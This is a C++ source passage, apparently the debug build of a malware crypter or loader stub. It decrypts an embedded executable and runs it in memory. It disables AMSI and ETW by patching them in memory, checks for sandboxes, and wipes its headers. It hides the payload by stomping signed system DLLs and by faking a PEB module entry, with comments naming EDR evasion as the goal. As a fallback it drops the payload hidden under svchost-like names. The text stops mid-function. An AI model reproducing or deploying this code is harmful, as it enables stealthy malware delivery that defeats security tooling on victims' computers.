// debug_exe_loader.cpp - development twin of exe_loader.cpp
// Payload is executed IN MEMORY (manual map). Disk drop is only a fallback.
// Every stage writes to loader_debug.log beside the exe and to the console.
#include <windows.h>
#include <string>
#include <vector>
#include <fstream>
#include <random>
#include <shlobj.h>
#include <tlhelp32.h>
#include <cstdio>
#include <cstdarg>
#include <cstdint>
#include <setjmp.h>
#include <winternl.h>


#define _DEBUG

// EMBEDDED_EXE_DATA_PLACEHOLDER

// PROTECTION_TOGGLES_START
// ANTI_DEBUG_TOGGLE
// ANTI_VM_TOGGLE
// ANTI_SANDBOX_TOGGLE
// BYPASS_AMSI_TOGGLE
// PATCH_ETW_TOGGLE
// PROTECTION_TOGGLES_END

// ---------------------------------------------------------------------------
// build-time encrypted strings (replaced by stub-builder.php)
// ---------------------------------------------------------------------------
struct EncryptedStrings {
    const std::string REGISTRY_KEY_PATH = "ENCRYPTED_REGISTRY_KEY_PATH";
    const std::string REGISTRY_VALUE_AUTHENTICATION = "ENCRYPTED_REGISTRY_VALUE_AUTHENTICATION";
    const std::string REGISTRY_VALUE_BUILD_ID = "ENCRYPTED_REGISTRY_VALUE_BUILD_ID";
    const std::string NTDLL_DLL = "ENCRYPTED_NTDLL_DLL";
    const std::string AMSI_DLL = "ENCRYPTED_AMSI_DLL";
    const std::string ETW_EVENT_WRITE = "ENCRYPTED_ETW_EVENT_WRITE";
    const std::string AMSI_SCAN_BUFFER = "ENCRYPTED_AMSI_SCAN_BUFFER";
    const std::string AUTHENTICATION = "ENCRYPTED_AUTHENTICATION";
    const std::string BUILD_ID = "ENCRYPTED_BUILD_ID";
    const std::string DECRYPTION_KEY = "ENCRYPTED_DECRYPTION_KEY";
};
static EncryptedStrings ES;

// ---------------------------------------------------------------------------
// trace: file beside the exe (fallback %TEMP%) + raw console write
// ---------------------------------------------------------------------------
static const std::wstring& LogPath() {
    static std::wstring path;
    if (!path.empty()) return path;

    wchar_t mod[MAX_PATH];
    DWORD n = GetModuleFileNameW(NULL, mod, MAX_PATH);
    if (n > 0 && n < MAX_PATH) {
        std::wstring m(mod);
        size_t slash = m.find_last_of(L'\\');
        if (slash != std::wstring::npos) path = m.substr(0, slash + 1) + L"loader_debug.log";
    }
    if (path.empty()) {
        wchar_t tmp[MAX_PATH];
        if (GetTempPathW(MAX_PATH, tmp) > 0) path = std::wstring(tmp) + L"loader_debug.log";
    }
    return path;
}

static void RawLine(const char* text, int len) {
    HANDLE h = GetStdHandle(STD_OUTPUT_HANDLE);
    DWORD mode = 0;
    if (h == INVALID_HANDLE_VALUE || h == NULL)
        h = CreateFileA("CONOUT$", GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE || h == NULL) return;
    if (!GetConsoleMode(h, &mode)) return;
    DWORD written = 0;
    WriteFile(h, text, (DWORD)len, &written, NULL);
    WriteFile(h, "\r\n", 2, &written, NULL);
}

static void Trace(const char* fmt, ...) {
    char buf[4096];
    va_list ap;
    va_start(ap, fmt);
    int n = vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    if (n <= 0) return;
    int len = (n < (int)sizeof(buf)) ? n : (int)sizeof(buf) - 1;

    RawLine(buf, len);

    const std::wstring& path = LogPath();
    if (path.empty()) return;
    HANDLE h = CreateFileW(path.c_str(), FILE_APPEND_DATA, FILE_SHARE_READ | FILE_SHARE_WRITE,
                           NULL, OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return;

    SYSTEMTIME st;
    GetLocalTime(&st);
    char stamp[64];
    int sl = snprintf(stamp, sizeof(stamp), "%04u-%02u-%02u %02u:%02u:%02u.%03u pid=%lu | ",
                      (unsigned)st.wYear, (unsigned)st.wMonth, (unsigned)st.wDay,
                      (unsigned)st.wHour, (unsigned)st.wMinute, (unsigned)st.wSecond,
                      (unsigned)st.wMilliseconds, (unsigned long)GetCurrentProcessId());
    if (sl < 0) sl = 0;

    DWORD written = 0;
    SetFilePointer(h, 0, NULL, FILE_END);
    WriteFile(h, stamp, (DWORD)sl, &written, NULL);
    WriteFile(h, buf, (DWORD)len, &written, NULL);
    WriteFile(h, "\r\n", 2, &written, NULL);
    CloseHandle(h);
}

static void OpenDebugConsole() {
    if (GetConsoleWindow() == NULL) {
        if (!AllocConsole()) AttachConsole(ATTACH_PARENT_PROCESS);
        if (GetConsoleWindow() != NULL) {
            FILE* fp = NULL;
            fp = freopen("CONOUT$", "w", stdout); (void)fp;
            fp = freopen("CONIN$", "r", stdin);   (void)fp;
            fp = freopen("CONOUT$", "w", stderr); (void)fp;
        }
    }
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);
    SetConsoleTitleW(L"DEBUG LOADER - in-memory map");
}

static void Box(const char* title, const char* text) {
    MessageBoxA(NULL, text, title, MB_OK | MB_SETFOREGROUND | MB_TOPMOST | MB_ICONINFORMATION);
}

// ---------------------------------------------------------------------------
// decrypt helpers
// ---------------------------------------------------------------------------
// 32 raw bytes, no text. Must match $seedKey in stub-builder.php and exe_loader.cpp.
static const unsigned char kSeedBytes[32] = {
    0xF7, 0x8A, 0xDA, 0x33, 0xE5, 0x2A, 0x6D, 0xE1,
    0xFE, 0x9C, 0xB9, 0x11, 0x7F, 0x56, 0x41, 0x51,
    0x73, 0xDB, 0x22, 0x00, 0x03, 0x48, 0x32, 0xC3,
    0xCD, 0x33, 0x50, 0xF7, 0xEE, 0x84, 0xE0, 0x3A
};

static const std::string& SeedKey() {
    static const std::string seed((const char*)kSeedBytes, sizeof(kSeedBytes));
    return seed;
}

std::string DecryptString(const std::string& encrypted, const std::string& key) {
    if (key.empty()) return std::string();
    std::string decrypted;
    decrypted.reserve(encrypted.size() / 4);

    for (size_t i = 0; i < encrypted.size(); ) {
        if (encrypted[i] == '\\' && i + 3 < encrypted.size() &&
            (encrypted[i + 1] == 'x' || encrypted[i + 1] == 'X')) {
            int hi = 0, lo = 0;
            bool ok = true;
            for (int k = 0; k < 2; k++) {
                char c = encrypted[i + 2 + k];
                int v;
                if (c >= '0' && c <= '9') v = c - '0';
                else if (c >= 'a' && c <= 'f') v = c - 'a' + 10;
                else if (c >= 'A' && c <= 'F') v = c - 'A' + 10;
                else { ok = false; v = 0; }
                if (k == 0) hi = v; else lo = v;
            }
            if (!ok) {
                decrypted.push_back(encrypted[i]);
                i++;
                continue;
            }
            unsigned char byte = (unsigned char)((hi << 4) | lo);
            // PHP stores (plain ^ key) + 1 wrapping at 256, so 0x00 means 0xFF
            unsigned char xored = byte ? (unsigned char)(byte - 1) : (unsigned char)0xFF;
            unsigned char plain = (unsigned char)(xored ^ (unsigned char)key[decrypted.size() % key.size()]);
            decrypted.push_back((char)plain);
            i += 4;
        } else {
            decrypted.push_back(encrypted[i]);
            i++;
        }
    }
    return decrypted;
}

std::string DecryptString(const std::string& encrypted) {
    return DecryptString(encrypted, SeedKey());
}

// wide view of an encrypted string; every literal here is ASCII, so a byte copy widens exactly
std::wstring W(const std::string& encrypted) {
    std::string plain = DecryptString(encrypted);
    return std::wstring(plain.begin(), plain.end());
}

std::vector<uint8_t> DecryptExeData(const std::vector<uint8_t>& encryptedData, const std::string& key) {
    std::vector<uint8_t> out(encryptedData.size());
    for (size_t i = 0; i < encryptedData.size(); i++) {
        out[i] = (uint8_t)(encryptedData[i] ^ (uint8_t)key[i % key.size()]);
    }
    return out;
}

// ---------------------------------------------------------------------------
// small utilities
// ---------------------------------------------------------------------------
void PatchMem(void* address, const std::vector<uint8_t>& bytes) {
    if (!address || bytes.empty()) return;
    DWORD old = 0;
    if (!VirtualProtect(address, bytes.size(), PAGE_EXECUTE_READWRITE, &old)) return;
    memcpy(address, bytes.data(), bytes.size());
    VirtualProtect(address, bytes.size(), old, &old);
    FlushInstructionCache(GetCurrentProcess(), address, bytes.size());
}

void BypassAMSI() {
    if (!enable_bypass_amsi) return;
    std::string sAmsi = DecryptString(ES.AMSI_DLL);
    HMODULE hAmsi = LoadLibraryA(sAmsi.c_str());
    if (!hAmsi) return;
    std::string sFunc = DecryptString(ES.AMSI_SCAN_BUFFER);
    void* pAmsiScanBuffer = (void*)GetProcAddress(hAmsi, sFunc.c_str());
    if (!pAmsiScanBuffer) return;
    std::vector<uint8_t> patch = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 }; // eax=E_INVALIDARG; ret
    PatchMem(pAmsiScanBuffer, patch);
    Trace("[trace] AMSI patched");
}

void PatchETW() {
    if (!enable_patch_etw) return;
    std::string sNtdll = DecryptString(ES.NTDLL_DLL);
    HMODULE hNtdll = LoadLibraryA(sNtdll.c_str());
    if (!hNtdll) return;
    std::string sFunc = DecryptString(ES.ETW_EVENT_WRITE);
    void* pEtwEventWrite = (void*)GetProcAddress(hNtdll, sFunc.c_str());
    if (!pEtwEventWrite) return;
    std::vector<uint8_t> patch = { 0x33, 0xC0, 0xC3 }; // xor eax,eax; ret
    PatchMem(pEtwEventWrite, patch);
    Trace("[trace] ETW patched");
}

void wipe_pe_header() {
    LPVOID base = (LPVOID)GetModuleHandleA(nullptr);
    if (!base) return;
    DWORD old = 0;
    if (!VirtualProtect(base, 0x1000, PAGE_READWRITE, &old)) return;
    memset(base, 0, 0x1000);
    VirtualProtect(base, 0x1000, old, &old);
    Trace("[trace] loader PE header wiped");
}

void SleepObfuscated(DWORD milliseconds) {
    DWORD chunk = 100;
    DWORD chunks = milliseconds / chunk;
    DWORD rest = milliseconds % chunk;
    for (DWORD i = 0; i < chunks; i++) {
        Sleep(chunk);
        volatile int dummy = 0;
        for (int j = 0; j < 100; j++) dummy += j;
    }
    if (rest) Sleep(rest);
}

bool is_safe_environment() {
    MEMORYSTATUSEX ms;
    ms.dwLength = sizeof(ms);
    if (!GlobalMemoryStatusEx(&ms)) return false;
    if (ms.ullTotalPhys < (2ULL * 1024 * 1024 * 1024)) return false;

    int width = GetSystemMetrics(SM_CXSCREEN);
    int height = GetSystemMetrics(SM_CYSCREEN);
    if (width <= 800 && height <= 600) return false;

    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return true;
    PROCESSENTRY32W pe;
    ZeroMemory(&pe, sizeof(pe));
    pe.dwSize = sizeof(pe);
    int n = 0;
    if (Process32FirstW(snap, &pe)) {
        do { n++; } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return n >= 30;
}

bool IsParentProcessExplorer() {
    DWORD ppid = 0;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return false;
    PROCESSENTRY32W pe;
    ZeroMemory(&pe, sizeof(pe));
    pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe)) {
        do {
            if (pe.th32ProcessID == GetCurrentProcessId()) { ppid = pe.th32ParentProcessID; break; }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    if (!ppid) return false;

    bool ok = false;
    snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return false;
    if (Process32FirstW(snap, &pe)) {
        do {
            if (pe.th32ProcessID == ppid) { ok = (wcscmp(pe.szExeFile, L"explorer.exe") == 0); break; }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return ok;
}

// ---------------------------------------------------------------------------
// registry
// ---------------------------------------------------------------------------
bool WriteAuthToRegistry(const std::string& auth) {
    std::string keyPath = DecryptString(ES.REGISTRY_KEY_PATH);
    std::string valueName = DecryptString(ES.REGISTRY_VALUE_AUTHENTICATION);

    int kn = MultiByteToWideChar(CP_UTF8, 0, keyPath.c_str(), -1, NULL, 0);
    std::vector<wchar_t> wideKey(kn);
    MultiByteToWideChar(CP_UTF8, 0, keyPath.c_str(), -1, wideKey.data(), kn);

    int vn = MultiByteToWideChar(CP_UTF8, 0, valueName.c_str(), -1, NULL, 0);
    std::vector<wchar_t> wideValue(vn);
    MultiByteToWideChar(CP_UTF8, 0, valueName.c_str(), -1, wideValue.data(), vn);

    HKEY hKey = NULL;
    LONG r = RegCreateKeyExW(HKEY_CURRENT_USER, wideKey.data(), 0, NULL,
                             REG_OPTION_NON_VOLATILE, KEY_WRITE, NULL, &hKey, NULL);
    if (r != ERROR_SUCCESS) return false;

    int an = MultiByteToWideChar(CP_UTF8, 0, auth.c_str(), -1, NULL, 0);
    std::vector<wchar_t> wideAuth(an);
    MultiByteToWideChar(CP_UTF8, 0, auth.c_str(), -1, wideAuth.data(), an);

    r = RegSetValueExW(hKey, wideValue.data(), 0, REG_SZ, (const BYTE*)wideAuth.data(),
                       (DWORD)((wideAuth.size() - 1) * sizeof(wchar_t)));
    RegCloseKey(hKey);
    return r == ERROR_SUCCESS;
}

bool WriteBuildIDToRegistry(const std::string& BuildID) {
    std::string keyPath = DecryptString(ES.REGISTRY_KEY_PATH);
    std::string valueName = DecryptString(ES.REGISTRY_VALUE_BUILD_ID);

    int kn = MultiByteToWideChar(CP_UTF8, 0, keyPath.c_str(), -1, NULL, 0);
    std::vector<wchar_t> wideKey(kn);
    MultiByteToWideChar(CP_UTF8, 0, keyPath.c_str(), -1, wideKey.data(), kn);

    int vn = MultiByteToWideChar(CP_UTF8, 0, valueName.c_str(), -1, NULL, 0);
    std::vector<wchar_t> wideValue(vn);
    MultiByteToWideChar(CP_UTF8, 0, valueName.c_str(), -1, wideValue.data(), vn);

    HKEY hKey = NULL;
    LONG r = RegCreateKeyExW(HKEY_CURRENT_USER, wideKey.data(), 0, NULL,
                             REG_OPTION_NON_VOLATILE, KEY_WRITE, NULL, &hKey, NULL);
    if (r != ERROR_SUCCESS) return false;

    int bn = MultiByteToWideChar(CP_UTF8, 0, BuildID.c_str(), -1, NULL, 0);
    std::vector<wchar_t> wideBuild(bn);
    MultiByteToWideChar(CP_UTF8, 0, BuildID.c_str(), -1, wideBuild.data(), bn);

    r = RegSetValueExW(hKey, wideValue.data(), 0, REG_SZ, (const BYTE*)wideBuild.data(),
                       (DWORD)((wideBuild.size() - 1) * sizeof(wchar_t)));
    RegCloseKey(hKey);
    return r == ERROR_SUCCESS;
}

// ---------------------------------------------------------------------------
// fallback: write payload to disk and start it (only when mapping fails)
// ---------------------------------------------------------------------------
std::wstring GenerateRandomFilename() {
    static const wchar_t* names[] = {
        L"svchost.exe", L"conhost.exe", L"RuntimeBroker.exe",
        L"SearchApp.exe", L"ShellExperienceHost.exe", L"dllhost.exe"
    };
    std::random_device rd;
    std::mt19937 gen(rd());
    std::uniform_int_distribution<> pick(0, (int)(sizeof(names) / sizeof(names[0])) - 1);
    std::wstring n = names[pick(gen)];

    std::uniform_int_distribution<> ch(0, 25);
    std::wstring suffix;
    for (int i = 0; i < 6; i++) suffix.push_back((wchar_t)(L'a' + ch(gen)));
    size_t dot = n.find_last_of(L'.');
    return n.substr(0, dot) + L"_" + suffix + L".exe";
}

bool DropAndRun(const std::vector<uint8_t>& data, bool hidden) {
    if (data.size() < 2 || data[0] != 'M' || data[1] != 'Z') {
        Trace("[trace] drop: payload does not start with MZ");
        return false;
    }

    wchar_t localApp[MAX_PATH];
    std::wstring dir;
    if (SUCCEEDED(SHGetFolderPathW(NULL, CSIDL_LOCAL_APPDATA, NULL, 0, localApp))) {
        dir = std::wstring(localApp) + L"\\";
        std::random_device rd;
        std::mt19937 gen(rd());
        std::uniform_int_distribution<> ch(0, 25);
        std::wstring sub;
        for (int i = 0; i < 8; i++) sub.push_back((wchar_t)(L'a' + ch(gen)));
        dir += sub;
        CreateDirectoryW(dir.c_str(), NULL);
    } else {
        wchar_t tmp[MAX_PATH];
        GetTempPathW(MAX_PATH, tmp);
        dir = std::wstring(tmp);
        if (!dir.empty() && dir.back() == L'\\') dir.pop_back();
    }

    std::wstring exePath = dir + L"\\" + GenerateRandomFilename();

    HANDLE hFile = CreateFileW(exePath.c_str(), GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        Trace("[trace] drop: CreateFileW failed %lu", (unsigned long)GetLastError());
        return false;
    }
    DWORD written = 0;
    BOOL wok = WriteFile(hFile, data.data(), (DWORD)data.size(), &written, NULL);
    CloseHandle(hFile);
    if (!wok || written != data.size()) {
        Trace("[trace] drop: WriteFile short (%lu of %lu)", (unsigned long)written, (unsigned long)data.size());
        return false;
    }

    if (hidden) SetFileAttributesW(exePath.c_str(), FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
    Trace("[trace] drop: written %ls (%lu bytes)", exePath.c_str(), (unsigned long)data.size());

    std::wstring cmd = L"\"" + exePath + L"\"";
    STARTUPINFOW si;
    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi;
    ZeroMemory(&pi, sizeof(pi));

    BOOL ok = CreateProcessW(exePath.c_str(), (LPWSTR)cmd.c_str(), NULL, NULL, FALSE,
                             CREATE_NO_WINDOW, NULL, dir.c_str(), &si, &pi);
    if (!ok) {
        Trace("[trace] drop: CreateProcessW failed %lu", (unsigned long)GetLastError());
        return false;
    }
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return true;
}

// ---------------------------------------------------------------------------
// in-memory execution
// ---------------------------------------------------------------------------
// flip to false while developing if the payload ever needs its own PE headers
// (FindResource / GetModuleFileName style lookups read them). Ignored on the
// stomp path, where the host DLL's headers are deliberately left in place.
static const bool kScrubMappedHeaders = true;

// honour the payload's own imagebase. Off means a random base, which spreads the
// mapped image and always exercises the relocation path.
static const bool kUsePreferredBase = false;

// write the payload into an executable section of a real signed system DLL.
// Costs one LoadLibrary, buys a region that looks like a normal mapped module.
static const bool kUseModuleStomp = true;

// mingw's g++ does not accept MSVC's __try/__except in C++, so the same job is
// done with a vectored handler + longjmp. One path for both compilers.
static jmp_buf g_guardJmp;
static volatile LONG g_guardCode = 0;
static volatile LONG g_guardArmed = 0;
static volatile DWORD g_guardThread = 0;

static LONG CALLBACK GuardHandler(PEXCEPTION_POINTERS info) {
    if (!g_guardArmed) return EXCEPTION_CONTINUE_SEARCH;

    // The payload keeps running after the entry call, so this handler stays
    // resident for the whole life of the process. It must therefore stay out of
    // the way: only the thread that armed it may be unwound, and only for a hard
    // fault. C++ exceptions (0xE06D7363) and first-chance SEH probing belong to
    // the payload and have to pass straight through, otherwise its own handlers
    // never run and a worker-thread fault longjmps across threads.
    if (GetCurrentThreadId() != g_guardThread) return EXCEPTION_CONTINUE_SEARCH;
    if (!info || !info->ExceptionRecord) return EXCEPTION_CONTINUE_SEARCH;

    const DWORD code = info->ExceptionRecord->ExceptionCode;
    switch (code) {
    case EXCEPTION_ACCESS_VIOLATION:
    case EXCEPTION_ILLEGAL_INSTRUCTION:
    case EXCEPTION_PRIV_INSTRUCTION:
    case EXCEPTION_INT_DIVIDE_BY_ZERO:
    case EXCEPTION_INT_OVERFLOW:
    case EXCEPTION_STACK_OVERFLOW:
    case EXCEPTION_ARRAY_BOUNDS_EXCEEDED:
    case EXCEPTION_IN_PAGE_ERROR:
        break;
    default:
        return EXCEPTION_CONTINUE_SEARCH;      // C++ throw, breakpoint, guard, etc.
    }

    g_guardArmed = 0;
    g_guardCode = (LONG)code;
    longjmp(g_guardJmp, 1);
    return EXCEPTION_CONTINUE_SEARCH; // not reached
}

typedef void (*GuardThunk)(void* arg);

static bool GuardedRun(GuardThunk thunk, void* arg, LONG* code) {
    PVOID handler = AddVectoredExceptionHandler(1, GuardHandler);
    g_guardCode = 0;
    g_guardThread = GetCurrentThreadId();
    g_guardArmed = 1;

    if (setjmp(g_guardJmp) == 0) {
        thunk(arg);
        g_guardArmed = 0;
        if (handler) RemoveVectoredExceptionHandler(handler);
        return true;
    }

    g_guardArmed = 0;
    if (handler) RemoveVectoredExceptionHandler(handler);
    if (code) *code = g_guardCode;
    return false;
}

// entry point call
static void* g_entryFn = NULL;
static void* g_entryBase = NULL;
static void EntryThunk(void*) {
    typedef BOOL(WINAPI* EntryFn)(HINSTANCE, DWORD, LPVOID);
    ((EntryFn)g_entryFn)((HINSTANCE)g_entryBase, DLL_PROCESS_ATTACH, NULL);
}

// TLS callback call
static PIMAGE_TLS_CALLBACK g_tlsCb = NULL;
static void* g_tlsBase = NULL;
static void TlsThunk(void*) {
    g_tlsCb((PVOID)g_tlsBase, DLL_PROCESS_ATTACH, NULL);
}

struct MapResult {
    bool ok;
    uint8_t* base;
    const char* path;      // "stomp" or "private"
    DWORD entryRva;
    uint64_t preferred;
    uint64_t delta;
    int sections;
    int relocs;
    int imports;
    int modules;
    int tlsCallbacks;
    char reason[192];
};

// ---------------- PEB module list ------------------------------------------
// A private image that is not in the PEB module list is the loudest difference
// between a mapped payload and a real one: GetModuleHandle by name,
// EnumProcessModules, GetModuleFileName(from an address) and any module walk in
// the payload itself all come back empty. The entry is CLONED from a real loaded
// module and then repointed, so ntdll's own fields (DdagNode, hash links,
// section pointer) stay coherent - a hand-built zeroed entry trips Win11's
// DLL-load walk the moment the payload loads anything.
static const bool kRegisterInPeb = true;

struct PlistEntry { void* Flink; void* Blink; };

struct PlistUnicode {
    USHORT Length;
    USHORT MaximumLength;
    wchar_t* Buffer;
};

struct PlistModule {
    PlistEntry InLoadOrderLinks;              // +0x00
    PlistEntry InMemoryOrderLinks;            // +0x10
    PlistEntry InInitializationOrderLinks;    // +0x20
    void* DllBase;                            // +0x30
    void* EntryPoint;                         // +0x38
    ULONG SizeOfImage;                        // +0x40
    PlistUnicode FullDllName;                 // +0x48
    PlistUnicode BaseDllName;                 // +0x58
    ULONG Flags;                              // +0x68
    USHORT ObsoleteLoadCount;                 // +0x6C
    USHORT TlsIndex;                          // +0x6E
};

struct PlistHead {
    BYTE pad[0x10];
    PlistEntry InLoadOrderModuleList;             // +0x10
    PlistEntry InMemoryOrderModuleList;           // +0x20
    PlistEntry InInitializationOrderModuleList;   // +0x30
};

static inline void RawCopy(void* dstp, const void* srcp, size_t len);

// an LDR_DATA_TABLE_ENTRY on Win10/11 x64 is ~0x130 bytes; clone generously
#define PEB_ENTRY_COPY 0x180

__declspec(align(16)) static BYTE g_pebEntryMem[PEB_ENTRY_COPY];
static wchar_t g_pebBaseName[64];
static wchar_t g_pebFullName[MAX_PATH];

static void ListInsertAfter(PlistEntry* anchor, PlistEntry* entry) {
    entry->Flink = anchor->Flink;
    entry->Blink = anchor;
    ((PlistEntry*)anchor->Flink)->Blink = entry;
    anchor->Flink = entry;
}

// drop a file named nopeb.flag next to the exe to compare both paths on one build
static bool PebRegistrationEnabled() {
    if (!kRegisterInPeb) return false;
    std::wstring log = LogPath();
    size_t slash = log.find_last_of(L'\\');
    if (slash == std::wstring::npos) return true;
    std::wstring flag = log.substr(0, slash + 1) + L"nopeb.flag";
    if (GetFileAttributesW(flag.c_str()) != INVALID_FILE_ATTRIBUTES) {
        Trace("[trace] map: PEB registration off (nopeb.flag beside the exe)");
        return false;
    }
    return true;
}

static bool RegisterModuleInPeb(uint8_t* base, DWORD sizeOfImage, DWORD entryRva) {
    if (!PebRegistrationEnabled()) return false;

    BYTE* peb = (BYTE*)NtCurrentTeb()->ProcessEnvironmentBlock;
    if (!peb) return false;
    PlistHead* ldr = *(PlistHead**)(peb + 0x18);
    if (!ldr) return false;

    // donor: first non-image module in load order, so the process exe stays first
    PlistEntry* head = &ldr->InLoadOrderModuleList;
    PlistEntry* cur = (PlistEntry*)head->Flink;
    BYTE* donor = NULL;
    int idx = 0;
    while (cur && cur != head && idx < 32) {
        if (idx > 0) { donor = (BYTE*)cur; break; }
        cur = (PlistEntry*)cur->Flink;
        idx++;
    }
    if (!donor) donor = (BYTE*)head->Flink;
    if (!donor) return false;

    RawCopy(g_pebEntryMem, donor, PEB_ENTRY_COPY);
    PlistModule* m = (PlistModule*)g_pebEntryMem;

    // pick a system DLL name that is not already in this process
    static const wchar_t* kCandidates[] = {
        L"dbghelp.dll", L"msvcp_win.dll", L"cryptbase.dll",
        L"winsta.dll", L"version.dll"
    };
    const wchar_t* chosen = NULL;
    for (size_t i = 0; i < sizeof(kCandidates) / sizeof(kCandidates[0]); i++) {
        if (GetModuleHandleW(kCandidates[i]) == NULL) { chosen = kCandidates[i]; break; }
    }
    if (!chosen) chosen = L"dbghelp.dll";

    wchar_t sys[MAX_PATH];
    UINT n = GetSystemDirectoryW(sys, MAX_PATH);
    if (n == 0 || n >= MAX_PATH) return false;

    size_t blen = 0;
    while (chosen[blen] && blen < 63) { g_pebBaseName[blen] = chosen[blen]; blen++; }
    g_pebBaseName[blen] = 0;

    size_t flen = 0;
    while (sys[flen] && flen < MAX_PATH - 64) { g_pebFullName[flen] = sys[flen]; flen++; }
    g_pebFullName[flen++] = L'\\';
    for (size_t i = 0; i <= blen; i++) g_pebFullName[flen + i] = g_pebBaseName[i];

    m->DllBase = base;
    m->EntryPoint = base + entryRva;
    m->SizeOfImage = sizeOfImage;
    m->FullDllName.Buffer = g_pebFullName;
    m->FullDllName.Length = (USHORT)((flen + blen) * sizeof(wchar_t));
    m->FullDllName.MaximumLength = (USHORT)sizeof(g_pebFullName);
    m->BaseDllName.Buffer = g_pebBaseName;
    m->BaseDllName.Length = (USHORT)(blen * sizeof(wchar_t));
    m->BaseDllName.MaximumLength = (USHORT)sizeof(g_pebBaseName);
    m->ObsoleteLoadCount = 0xFFFF;   // static-link count, like a real image
    m->TlsIndex = 0;

    ListInsertAfter(&ldr->InLoadOrderModuleList, &m->InLoadOrderLinks);
    ListInsertAfter(&ldr->InMemoryOrderModuleList, &m->InMemoryOrderLinks);
    ListInsertAfter(&ldr->InInitializationOrderModuleList, &m->InInitializationOrderLinks);

    Trace("[trace] map: registered in PEB as %ls (cloned entry)", g_pebFullName);
    return true;
}

static void MapNote(MapResult* mr, const char* fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(mr->reason, sizeof(mr->reason), fmt, ap);
    va_end(ap);
    Trace("  map: %s", mr->reason);
}

// Copy without touching the CRT. EDR products hook memcpy/memset far more often
// than they hook VirtualAlloc, so the image never passes through a hooked stub.
static inline void RawCopy(void* dstp, const void* srcp, size_t len) {
    uint32_t* d = (uint32_t*)dstp;
    const uint32_t* s = (const uint32_t*)srcp;
    size_t words = len / sizeof(uint32_t);
    for (size_t i = 0; i < words; i++) d[i] = s[i];
    size_t done = words * sizeof(uint32_t);
    unsigned char* db = (unsigned char*)dstp;
    const unsigned char* sb = (const unsigned char*)srcp;
    for (size_t i = done; i < len; i++) db[i] = sb[i];
}

static inline void RawZero(void* dstp, size_t len) {
    volatile unsigned char* d = (volatile unsigned char*)dstp;
    for (size_t i = 0; i < len; i++) d[i] = 0;
}

// patch the payload's own headers once it is mapped: a memory scanner finds no
// clean MZ/PE, no section names and no import names in the header page
static void ScrubMappedHeaders(uint8_t* base, DWORD sizeOfHeaders) {
    if (!kScrubMappedHeaders || !base || !sizeOfHeaders) return;
    DWORD old = 0;
    if (!VirtualProtect(base, sizeOfHeaders, PAGE_READWRITE, &old)) return;
    RawZero(base, sizeOfHeaders);
    DWORD back = 0;
    VirtualProtect(base, sizeOfHeaders, PAGE_READONLY, &back);
}

// ---------------- module stomping ------------------------------------------
// A private PAGE_READWRITE image is the easiest thing in the world to find:
// MEM_PRIVATE, executable, not in the PEB module list. Stomping writes the
// payload into an executable section of a real, signed, already-mapped system
// DLL instead, so the region carries a legitimate module name, path and header
// while the code inside is ours. Falls back to a private map when no host
// section is big enough.
static const char* kStompHosts[] = {
    "msmpeg2vdec.dll", "WindowsCodecs.dll", "wmvdspa.dll",
    "propsys.dll", "msdmo.dll", "twinapi.dll"
};

struct StompHost {
    HMODULE mod;
    uint8_t* addr;
    size_t size;
    const char* name;
};

static bool FindStompHost(size_t need, StompHost* out) {
    for (size_t h = 0; h < sizeof(kStompHosts) / sizeof(kStompHosts[0]); h++) {
        HMODULE mod = LoadLibraryA(kStompHosts[h]);
        if (!mod) continue;

        IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)mod;
        if (dos->e_magic != IMAGE_DOS_SIGNATURE) continue;
        IMAGE_NT_HEADERS64* nt = (IMAGE_NT_HEADERS64*)((uint8_t*)mod + dos->e_lfanew);
        if (nt->Signature != IMAGE_NT_SIGNATURE) continue;

        IMAGE_SECTION_HEADER* sec = IMAGE_FIRST_SECTION(nt);
        uint8_t* best = NULL;
        size_t bestSize = 0;
        for (int i = 0; i < nt->FileHeader.NumberOfSections; i++) {
            const DWORD ch = sec[i].Characteristics;
            if (!(ch & IMAGE_SCN_MEM_EXECUTE)) continue;
            size_t size = sec[i].Misc.VirtualSize ? sec[i].Misc.VirtualSize : sec[i].SizeOfRawData;
            if (size < need) continue;
            if (size > bestSize) {
                bestSize = size;
                best = (uint8_t*)mod + sec[i].VirtualAddress;
            }
        }
        if (best) {
            out->mod = mod;
            out->addr = best;
            out->size = bestSize;
            out->name = kStompHosts[h];
            Trace("[trace] map: stomp host '%s' section %lu bytes at 0x%p",
                  out->name, (unsigned long)bestSize, (void*)best);
            return true;
        }
        Trace("[trace] map: stomp host '%s' has no %lu byte exec section",
              kStompHosts[h], (unsigned long)need);
    }
    return false;
}

// ---------------- the map itself -------------------------------------------
static bool MapPayload(const std::vector<uint8_t>& file, MapResult* mr) {
    ZeroMemory(mr, sizeof(*mr));
    mr->ok = false;
    mr->path = "private";

    if (file.size() < 0x200) { MapNote(mr, "file too small (%lu bytes)", (unsigned long)file.size()); return false; }
